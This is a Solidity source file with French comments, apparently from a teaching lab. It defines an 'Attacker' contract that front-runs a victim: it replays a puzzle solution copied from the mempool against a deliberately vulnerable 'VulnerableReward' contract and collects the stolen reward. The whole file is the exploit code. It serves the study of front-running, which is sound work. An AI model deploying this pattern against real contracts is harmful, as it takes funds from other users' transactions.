// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import {VulnerableReward} from "./VulnerableReward.sol";

/// @title Attacker
/// @notice Contrat malveillant de laboratoire : rejoue la solution vue dans le
///         mempool avant la transaction de la victime.
contract Attacker {
    VulnerableReward public target;

    constructor(address _target) {
        target = VulnerableReward(_target);
    }

    function attack(string calldata solution) external {
        target.solve(solution);
    }

    /// Permet de recevoir la récompense volée.
    receive() external payable {}
}